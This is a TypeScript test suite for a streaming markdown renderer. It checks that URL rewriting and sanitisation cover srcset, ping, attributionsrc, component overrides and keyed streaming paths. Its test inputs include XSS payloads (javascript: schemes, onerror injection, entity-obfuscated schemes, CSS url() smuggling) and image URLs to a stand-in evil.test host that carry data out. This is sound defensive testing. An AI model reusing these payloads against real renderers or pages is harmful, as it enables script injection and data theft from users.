import { test, expect, beforeAll } from "bun:test";
import { readFileSync } from "node:fs";
import { GlobalWindow } from "happy-dom";
import { renderToStaticMarkup } from "react-dom/server";
import type { BrookClient } from "../src/client";
import { mountBrookMarkdown, type MountOptions } from "../src/dom";
import { htmlToReact } from "../src/html-to-react";
import { transformHtmlUrls } from "../src/html-urls";
import { BrookMarkdown } from "../src/react";
import { initBrook, parseToBlocks, renderToString } from "../src/server";
import { createUrlPolicy } from "../src/url-policy";
import { BrookMarkdownStatic } from "../src/server-react";
import type { Block, UrlTransform } from "../src/types";

// Which attributes `urlTransform` reaches, and where. Every case runs through the
// DOM renderer, the React walker and the string rewriter, because a URL that only one
// of them covers is a hole in the others.

beforeAll(() => {
  const win = new GlobalWindow();
  const g = globalThis as Record<string, unknown>;
  for (const k of ["document", "HTMLElement", "Element", "Node", "navigator"]) {
    g[k] = (win as unknown as Record<string, unknown>)[k];
  }
});

/** The slice of BrookClient the renderer reads, holding whatever a test sets. */
function fakeClient(blocks: Block[] = []) {
  let notify = () => {};
  const client = {
    getSnapshot: () => blocks,
    subscribe: (fn: () => void) => {
      notify = fn;
      return () => {};
    },
    __noteRebuild() {},
  } as unknown as BrookClient;
  return {
    client,
    show(next: Block[]) {
      blocks = next;
      notify();
    },
  };
}

const block = (html: string, extra: Partial<Block> = {}): Block => ({
  id: 1, kind: { type: "Paragraph" }, start: 0, end: html.length, html, open: false, speculative: false, ...extra,
});

function dom(blocks: Block[], options: MountOptions): HTMLElement {
  const host = document.createElement("div");
  mountBrookMarkdown(fakeClient(blocks).client, host, { batch: false, ...options });
  return host;
}

const viaDom = (html: string, urlTransform: UrlTransform) =>
  dom([block(html)], { urlTransform }).querySelector(".brook-block")!.innerHTML;
const viaReact = (html: string, urlTransform: UrlTransform) =>
  renderToStaticMarkup(<>{htmlToReact(html, {}, undefined, { urlTransform })}</>);
const walkers = [["DOM", viaDom], ["React", viaReact], ["String", transformHtmlUrls]] as const;

const blockEvil: UrlTransform = (url) => (url.includes("evil") ? "" : url);

for (const [name, render] of walkers) {
  test(`${name}: every attribute that makes a request goes through urlTransform`, () => {
    const seen: string[] = [];
    render(
      '<p><a href="/a" ping="/p1 /p2">x</a><img src="/s" srcset="/s1 1x, /s2 2x">' +
        '<img src="/i" attributionsrc="/r1 /r2"><video poster="/v"></video></p><table background="/bg"><tbody><tr><td>c</td></tr></tbody></table>',
      (url, ctx) => {
        seen.push(`${ctx.tag} ${ctx.attr} ${url}`);
        return url;
      },
    );
    expect(seen.sort()).toEqual(
      [
        "a href /a", "a src /p1", "a src /p2", "img src /s", "img src /s1", "img src /s2",
        "video poster /v", "table src /bg", "img src /i", "img src /r1", "img src /r2",
      ].sort(),
    );
  });

  test(`${name}: a blocked srcset candidate is dropped and the rest kept`, () => {
    const out = render('<img alt="i" srcset="https://evil.test/a 1x, /ok.png 2x, https://evil.test/b 3x">', blockEvil);
    expect(out).toContain('srcset="/ok.png 2x"');
    expect(out).not.toContain("evil");
  });

  test(`${name}: srcset, ping and attributionsrc are removed when nothing survives`, () => {
    const out = render(
      '<img alt="i" srcset="https://evil.test/a 1x, https://evil.test/b 2x"><a href="/x" ping="https://evil.test/p">l</a>' +
        '<img alt="j" attributionsrc="https://evil.test/r">',
      blockEvil,
    );
    expect(out).not.toContain("evil");
    expect(out).not.toContain("srcset");
    expect(out).not.toContain("ping");
    expect(out).not.toContain("attributionsrc");
    expect(out).toContain('alt="i"');
  });

  // Splitting on "," would hand the transform "/w_1" and "evil.test/x 2x".
  test(`${name}: srcset is split where the browser splits it`, () => {
    const seen: string[] = [];
    const out = render('<img srcset="/w_1,h_2/a.png 1x,https://evil.test/x, /last 100w">', (url) => {
      seen.push(url);
      return blockEvil(url, { tag: "img", attr: "src" });
    });
    expect(seen).toEqual(["/w_1,h_2/a.png", "https://evil.test/x", "/last"]);
    expect(out).toContain('srcset="/w_1,h_2/a.png 1x, /last 100w"');
  });

  test(`${name}: a transform result cannot smuggle in a second srcset candidate`, () => {
    const out = render('<img srcset="/a 1x">', () => "/p, https://evil.test/x 9x,");
    expect(out).toContain('srcset="/p,%20https://evil.test/x%209x%2C 1x"');
  });

  test(`${name}: a dangerous scheme from the transform cannot enter a srcset`, () => {
    expect(render('<img srcset="/a 1x">', () => "javascript:alert(1)")).not.toContain("javascript");
  });

  test(`${name}: no urlTransform, no change`, () => {
    const html = '<p><img src="/s" srcset="https://evil.test/a 1x"></p>';
    const plain = name === "DOM"
      ? dom([block(html)], {}).querySelector(".brook-block")!.innerHTML
      : renderToStaticMarkup(<>{htmlToReact(html, {})}</>);
    expect(plain).toContain('srcset="https://evil.test/a 1x"');
  });
}

// ── renderToString ───────────────────────────────────────────────────────────

const EVERYTHING = `# A "quoted" & <escaped> heading's

Text with [a link](https://a.test/x?a=1&b=2 "it's a \\"title\\"") and ![an "image"](/i.png 'a > b'),
<https://auto.test/?q='x'>, \`<code> & "more"\`, **bold**, ~~gone~~, 1 < 2 > 0, &copy; &amp;amp; a  
break and \\<not a tag> $x < y & z$ <b title="t">b</b> <kbd>K</kbd> <br> <img src='/raw.png' alt='q"q'>[^n].

- [x] done
- [ ] open

  loose

3. three

| a | b |
|:-:|--:|
| ![c](/c.png) | \`x\` |

> [!NOTE]
> note

\`\`\`js title="a.js"
const a = "<b>" + 'c' && d;
\`\`\`

$$
a < b
$$

<card image="https://a.test/c.png" label="a &amp; b">

inner

</card>

---

[^n]: A note.
`;

const SPEC: { markdown: string }[] = JSON.parse(
  readFileSync(new URL("../../../crates/brookmd-core/tests/cmark-spec.json", import.meta.url), "utf8"),
);

test("renderToString: a transform that changes nothing changes nothing", async () => {
  await initBrook();
  const all = {
    softBreaks: true, dirAuto: true, a11y: true, gfmMath: true, gfmFootnotes: true, gfmAlerts: true, blockData: true,
    blockHtml: true, componentTags: ["card"],
  };
  for (const config of [{}, all, { ...all, htmlAllowlist: ["b", "kbd", "br", "img"] }]) {
    const plain = renderToString(EVERYTHING, { config });
    expect(plain).toContain('href="https://a.test/x?a=1&amp;b=2"');
    expect(renderToString(EVERYTHING, { config, urlTransform: (url) => url })).toBe(plain);
    for (const { markdown } of SPEC) {
      expect(renderToString(markdown, { config, urlTransform: (url) => url })).toBe(renderToString(markdown, { config }));
    }
  }
});

test("renderToString: createUrlPolicy blocks other origins", async () => {
  await initBrook();
  const markdown = "![chart](https://evil.test/q?d=secret) ![own](https://app.test/a.png) [link](https://evil.test/)";
  const html = renderToString(markdown, { urlTransform: createUrlPolicy({ baseUrl: "https://app.test/" }) });
  expect(html).not.toContain("evil.test/q");
  expect(html).toContain('alt="chart"');
  expect(html).toContain('src="https://app.test/a.png"');
  expect(html).toContain('href="https://evil.test/"');
});

test("String: a transform's result is scheme-checked and cannot leave its attribute", () => {
  const at = (url: string) => transformHtmlUrls('<a href="/x">l</a>', () => url);
  expect(at("javascript:alert(1)")).toBe('<a href="#">l</a>');
  expect(at('"><img src=x onerror=alert(1)>')).toBe('<a href="&quot;&gt;&lt;img src=x onerror=alert(1)&gt;">l</a>');
  // An entity this file does not know must not come back to life in the browser.
  expect(transformHtmlUrls('<a href="java&Tab;script:alert(1)">l</a>', (url) => url)).toBe(
    '<a href="java&amp;Tab;script:alert(1)">l</a>',
  );
});

test("renderToString: entities in raw HTML are not escaped a second time", async () => {
  await initBrook();
  const markdown = '<p title="&eacute;&lt;b&gt; &amp;Tab; a & b">caf&eacute; <img alt="caf&eacute;" src="/a.png?x=1&amp;y=2"></p>\n';
  const options = { config: { unsafeHtml: true } };
  expect(renderToString(markdown, { ...options, urlTransform: (url) => url })).toBe(renderToString(markdown, options));
});

test("String: an entity that is not decoded cannot get a style past the check", () => {
  expect(transformHtmlUrls('<p style="background:url&lpar;https://evil.test/a&rpar;">', (url) => url)).toBe(
    '<p style="background:url&amp;lpar;https://evil.test/a&amp;rpar;">',
  );
});

test("String: markup that could hide a tag from the tokenizer is written out again, escaped", () => {
  const E = '<img src="https://evil.test/a">';
  for (const [html, out] of [
    [`<!-->${E}-->x`, "x"],
    [`<!doctype ">${E}`, "<img>"],
    [`<textarea><p title="</textarea>${E.replace(/"/g, "'")}">`, "<textarea><p title=\"&lt;/textarea&gt;&lt;img src=&#39;https://evil.test/a&#39;&gt;\">"],
    [`<p title='${E}'>`, "<p title=\"&lt;img src=&quot;https://evil.test/a&quot;&gt;\">"],
    [`<img/src="https://evil.test/a"/onerror=alert(1)>`, "<img>"],
    [`<img src="https://evil.test/a`, "<img>"],
    [`<p style="background:url(https://evil.test/a);background:red">`, "<p>"],
    [`<p style="background:u\\72l(https://evil.test/a)">`, "<p>"],
    [`<p style="position:/**/fixed">`, "<p>"],
    [`<p style="text-align:left">`, '<p style="text-align:left">'],
    [`<form action="javascript:alert(1)" onsubmit="x()">`, '<form action="#">'],
    [`a < b </ c> <3`, "a &lt; b  &lt;3"],
  ]) {
    expect(transformHtmlUrls(html, blockEvil)).toBe(out);
  }
});

test("a hostile srcset is parsed in linear time", () => {
  const n = 200_000;
  const started = performance.now();
  viaReact(`<img srcset="/a ${"1".repeat(n)}z, /b${",".repeat(n)}c 1x, /d (${"(".repeat(n)}">`, () => `a${",".repeat(n)}b`);
  expect(performance.now() - started).toBeLessThan(2000);
});

// ── component overrides ──────────────────────────────────────────────────────
// Reasoning blocks are the usual override, and the model writes their content.

const think = (inner: string, attrs: [string, string][] = []): Block =>
  block(`<think>\n${inner}\n</think>`, { kind: { type: "Component", data: { tag: "think", attrs } } });
const EVIL_IMG = '<p>5% <img src="https://evil.test/q?d=1" alt="i" srcset="https://evil.test/r 2x"></p>';

test("React: a component override's children and attrs are transformed", () => {
  const out = renderToStaticMarkup(
    <BrookMarkdown
      client={fakeClient([think(EVIL_IMG, [["src", "https://evil.test/a"], ["title", "t"]])]).client}
      urlTransform={blockEvil}
      decorators={[{ match: "5%", replace: (t) => <mark>{t}</mark> }]}
      components={{ think: ({ children, attrs }: any) => <aside><img {...attrs} />{children}</aside> }}
    />,
  );
  expect(out).not.toContain("evil");
  expect(out).toContain('<img title="t"/>');
  expect(out).toContain('<mark>5%</mark> <img alt="i"/>');
});

test("DOM: a string override is transformed and, for a component tag, decorated", () => {
  const host = dom([think(EVIL_IMG)], {
    urlTransform: blockEvil,
    decorators: [{ match: "5%", replace: () => "[five]" }],
    components: { think: (p) => `<aside>${p.html}</aside>` },
  });
  expect(host.innerHTML).toContain('<aside><p>[five] <img src="" alt="i"></p></aside>');
});

test("DOM: an element override is transformed, root included", () => {
  const host = dom([think(EVIL_IMG + '<p><a href="https://evil.test/root">r</a></p>')], {
    urlTransform: blockEvil,
    components: {
      think: (p) => {
        const a = document.createElement("a");
        a.setAttribute("href", "https://evil.test/root");
        a.innerHTML = p.html;
        return a;
      },
    },
  });
  expect(host.innerHTML).not.toContain("evil");
});

test("DOM: an element returned again on every patch is not transformed twice", () => {
  const el = document.createElement("a");
  el.setAttribute("href", "/x");
  const { client, show } = fakeClient([think('<p><a href="/x">a</a></p>')]);
  mountBrookMarkdown(client, document.createElement("div"), {
    batch: false,
    urlTransform: (url) => `/proxy?u=${url}`,
    components: { think: () => el },
  });
  show([think('<p><a href="/x">ab</a></p>')]);
  expect(el.getAttribute("href")).toBe("/proxy?u=/x");
});

// An override may already proxy what it shows, and it has links of its own. As in the
// React renderer, only the document's URLs are the transform's business.
const proxy = (url: string) => "https://proxy.app/?u=" + encodeURIComponent(url);
const IMG = "https://img.test/a.png";
const OWN = `<img src="/brand/logo.svg"><a href="/settings">s</a><img src="${proxy(IMG)}">`;
const doc = `<p><img src="${IMG}" srcset="${IMG} 2x"></p>`;
const shown = `<p><img src="${proxy(IMG)}" srcset="${proxy(IMG)} 2x"></p>`;

test("DOM: urlTransform leaves the URLs an override writes itself", () => {
  const asString = dom([think(doc)], {
    urlTransform: proxy,
    components: { think: (p) => `<aside>${OWN}${p.html}</aside>` },
  });
  expect(asString.querySelector("aside")!.innerHTML).toBe(OWN + shown);
  const asElement = dom([think(doc)], {
    urlTransform: proxy,
    components: {
      think: (p) => {
        const aside = document.createElement("aside");
        aside.innerHTML = OWN + p.html;
        return aside;
      },
    },
  });
  expect(asElement.querySelector("aside")!.innerHTML).toBe(OWN + shown);
});

test("DOM: a URL an override takes from a component's attribute, or reads back resolved, is the document's", () => {
  const card: Block = block(`<card image="https://evil.test/c.png"><p><a href="https://evil.test">x</a></p></card>`, {
    kind: { type: "Component", data: { tag: "card", attrs: [["image", "https://evil.test/c.png"]] } },
  });
  const host = dom([card], {
    urlTransform: blockEvil,
    components: {
      card: (p) => {
        const el = document.createElement("div");
        el.innerHTML = `<img src="${p.attrs!.image}"><a href="${new URL("https://evil.test").href}">x</a>`;
        return el;
      },
    },
  });
  expect(host.innerHTML).toContain("<img");
  expect(host.innerHTML).not.toContain("evil");
});

// ── keyed streaming paths ────────────────────────────────────────────────────
// An open table / list / blockquote is rendered piecewise from its structured
// data. The `html` here is deliberately WRONG, so output built from it (instead
// of from the pieces) fails these tests rather than passing by another route.

const open = (type: Block["kind"]["type"], html: string, data: unknown): Block =>
  block(html, { kind: { type, data }, open: true });
const cell = (html: string) => ({ text: "", html });
const LINK = '<a href="https://evil.test/a">12%</a> 34%';
const KEYED: [string, Block, Block][] = [
  [
    "list",
    open("List", "<ul>stale</ul>", { ordered: false, start: 1, items: [{ html: LINK }] }),
    open("List", "<ul>stale!</ul>", { ordered: false, start: 1, items: [{ html: LINK }, { html: LINK }] }),
  ],
  [
    "table",
    open("Table", "<table>stale</table>", { headers: [cell(LINK)], aligns: [null], rows: [] }),
    open("Table", "<table>stale!</table>", { headers: [cell(LINK)], aligns: [null], rows: [[cell(LINK)]] }),
  ],
  [
    "blockquote",
    open("Blockquote", "<blockquote>stale</blockquote>", { nested: [{ html: `<p>${LINK}</p>` }] }),
    open("Blockquote", "<blockquote>stale!</blockquote>", {
      nested: [{ html: `<p>${LINK}</p>` }, { html: `<p>${LINK}</p>` }],
    }),
  ],
];
const pct = { match: /\d+%/g, replace: (t: string) => `[${t}]` };

for (const [name, first, second] of KEYED) {
  test(`DOM: an open ${name} is transformed piecewise, on build and on patch`, () => {
    const { client, show } = fakeClient([first]);
    const host = document.createElement("div");
    mountBrookMarkdown(client, host, { batch: false, urlTransform: () => "/safe", decorators: [pct] });
    const settled = host.querySelector("li, th, blockquote > p")!;
    for (const pieces of [1, 2]) {
      const html = host.innerHTML;
      expect(html).not.toContain("stale");
      expect(html).not.toContain("evil");
      expect(html.split('<a href="/safe">12%</a> [34%]').length - 1).toBe(pieces);
      show([second]);
    }
    // The finished piece keeps its node: it was not rendered again.
    expect(host.querySelector("li, th, blockquote > p")).toBe(settled);
  });

  test(`React: an open ${name} is transformed piecewise`, () => {
    const html = renderToStaticMarkup(
      <BrookMarkdown client={fakeClient([second]).client} urlTransform={() => "/safe"} decorators={[pct]} />,
    );
    expect(html).not.toContain("stale");
    expect(html.split('<a href="/safe">12%</a> [34%]').length - 1).toBe(2);
  });

  // `skipInside` names tags outside the piece's own html.
  test(`an open ${name} honours skipInside for its enclosing tags`, () => {
    const enclosing = { list: "ul", table: "table", blockquote: "blockquote" }[name]!;
    const decorators = [{ ...pct, skipInside: [enclosing] }];
    expect(dom([second], { decorators }).textContent).not.toContain("[");
    expect(
      renderToStaticMarkup(<BrookMarkdown client={fakeClient([second]).client} decorators={decorators} />),
    ).not.toContain("[");
  });
}

// The keyed paths write some tags themselves. An override of one has to apply
// there too, or the element type changes when the block closes.
test("React: tag overrides apply to an open table, blockquote and alert as they will once closed", async () => {
  await initBrook();
  const tag = (Tag: "table" | "thead" | "tbody" | "tr" | "th" | "td" | "blockquote" | "div" | "p") =>
    ({ children, ...attrs }: any) => <Tag data-default="1" style={{ color: "red" }} {...attrs} data-ov={Tag}>{children}</Tag>;
  const components = Object.fromEntries(
    (["table", "thead", "tbody", "tr", "th", "td", "blockquote", "div", "p"] as const).map((t) => [t, tag(t)]),
  );
  const markdown = `| a | b |\n|:-:|---|\n| ${LINK} | x |\n| y | z |\n\n> one\n>\n> two\n\n> [!NOTE]\n> three\n`;
  const blocks = parseToBlocks(markdown, { config: { blockData: true, dirAuto: true, a11y: true } });
  expect(blocks.map((b) => b.kind.type)).toEqual(["Table", "Blockquote", "Alert"]);
  for (const props of [{}, { urlTransform: (url: string) => url }, { decorators: [pct] }]) {
    for (const b of blocks) {
      const html = (open: boolean) =>
        renderToStaticMarkup(
          <BrookMarkdown client={fakeClient([{ ...b, open }]).client} components={components} {...props} />,
        ).replace(" brook-open", "").replace(/\n/g, "");
      expect(html(false)).toContain(b.kind.type === "Table" ? 'data-ov="tr"' : 'data-ov="p"');
      expect(html(true)).toBe(html(false));
    }
  }
});

test("the sanitizer drops attributionsrc, which is requested before any renderer could rewrite it", async () => {
  await initBrook();
  const config = { htmlAllowlist: [], blockHtml: true, blockData: true };
  const markdown = 'a <img src="/own.png" attributionsrc="https://evil.test/?d=1"> b\n';
  const out = renderToStaticMarkup(<BrookMarkdownStatic content={markdown} config={config} />);
  expect(out).toContain('src="/own.png"');
  expect(out).not.toContain("evil");
});

test("`hidden` content stays hidden in React, as in the HTML it is made from", async () => {
  await initBrook();
  const config = { htmlAllowlist: [], blockHtml: true };
  const options = [{}, { urlTransform: (u: string) => u }, { decorators: [{ match: "nothing", replace: () => "" }] }, { components: { b: "b" } }];
  for (const more of options) {
    const at = (content: string) => renderToStaticMarkup(<BrookMarkdownStatic content={content} config={config} {...(more as object)} />);
    expect(at("<div hidden>secret</div>\n")).toContain('<div hidden="">secret</div>');
    expect(at("x <span hidden>secret</span> y")).toContain('<span hidden="">secret</span>');
  }
});

// The keyed list writes its own `<ul>`, `<ol>` and `<li>`, so it has to restate `dir`.
// Without it a right-to-left list streams from the wrong side and flips when it closes.
test("an open list keeps dir=\"auto\" on its tags, with and without a transform", () => {
  for (const [ordered, tag] of [[false, 'ul dir="auto"'], [true, 'ol dir="auto" start="3"']] as const) {
    const list = (dir: boolean, ...items: string[]): Block => {
      const attr = dir ? ' dir="auto"' : "";
      const body = items.map((h) => `<li${attr}>${h}</li>\n`).join("");
      const html = `<${dir ? tag : tag.replace(' dir="auto"', "")}>\n${body}</${tag.slice(0, 2)}>`;
      return open("List", html, { ordered, start: ordered ? 3 : 1, items: items.map((h) => ({ html: h })) });
    };
    for (const props of [{}, { urlTransform: (u: string) => u }, { decorators: [pct] }]) {
      for (const dir of [true, false]) {
        const { client, show } = fakeClient([list(dir, "a")]);
        const host = document.createElement("div");
        mountBrookMarkdown(client, host, { batch: false, ...props });
        // Whitespace between items aside, what is on screen is what the core wrote.
        const settled = (b: Block) => b.html.replace(/\n/g, "");
        expect(host.innerHTML).toContain(settled(list(dir, "a")));
        show([list(dir, "ab", "c")]); // one item rewritten, one appended
        expect(host.innerHTML).toContain(settled(list(dir, "ab", "c")));
        expect(
          renderToStaticMarkup(<BrookMarkdown client={fakeClient([list(dir, "ab", "c")]).client} {...props} />),
        ).toContain(settled(list(dir, "ab", "c")));
      }
    }
  }
});

// A `.math` node's text is TeX, which `brookmd/enhance` reads back to typeset and copy.
test("decorators leave math source alone by default, inline, display and in a table cell", () => {
  const math = '<span class="math math-inline">a -&gt; b</span>';
  const html = `<p>x -&gt; y ${math} <span class="math math-display">c -&gt; d</span></p>`;
  const arrow = { match: "->", replace: () => "→" };
  const row = open("Table", "<table></table>", { headers: [cell(math)], aligns: [null], rows: [[cell(math)]] });
  const both = (b: Block, decorators: any[]) => [
    dom([b], { decorators }).innerHTML,
    renderToStaticMarkup(<BrookMarkdown client={fakeClient([b]).client} decorators={decorators} />),
  ];
  for (const out of both(block(html), [arrow])) expect(out).toContain(html.replace("x -&gt; y", "x → y"));
  for (const out of both(row, [arrow])) expect(out.split(math).length - 1).toBe(2);
  // `skipInside` still decides, and a class that only starts like it is not math.
  for (const out of both(block(html), [{ ...arrow, skipInside: [] }])) expect(out).not.toContain("-&gt;");
  for (const out of both(block('<p class="mathy">a -&gt; b</p>'), [arrow])) expect(out).toContain("a → b");
});
